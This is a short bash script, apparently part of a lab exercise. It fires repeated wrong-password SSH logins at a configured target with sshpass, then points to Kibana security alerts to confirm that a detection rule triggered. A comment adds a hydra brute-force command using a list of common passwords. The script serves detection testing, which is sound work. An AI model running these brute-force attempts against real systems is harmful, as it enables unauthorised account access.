#!/usr/bin/env bash
# Step 3 (Linux/Kali attacker): fail SSH logins repeatedly. Needs: apt install sshpass
set -euo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
set -a; source "$HERE/../.env"; set +a

echo "[*] ${ATTEMPTS} wrong-password SSH attempts against ${TARGET_USER}@${TARGET_IP}"
for i in $(seq 1 "${ATTEMPTS}"); do
  sshpass -p "wrong-password-$i" ssh -o StrictHostKeyChecking=no \
    -o PreferredAuthentications=password -o PubkeyAuthentication=no \
    -o ConnectTimeout=5 "${TARGET_USER}@${TARGET_IP}" true || true
done
echo "[+] Done. Check Kibana -> Security -> Alerts (rule runs every 1m)."

# More realistic (Kali):
#   printf '123456\npassword\nadmin\nletmein\nqwerty\n' > /tmp/pw.txt
#   hydra -l "${TARGET_USER}" -P /tmp/pw.txt -t 4 ssh://"${TARGET_IP}"
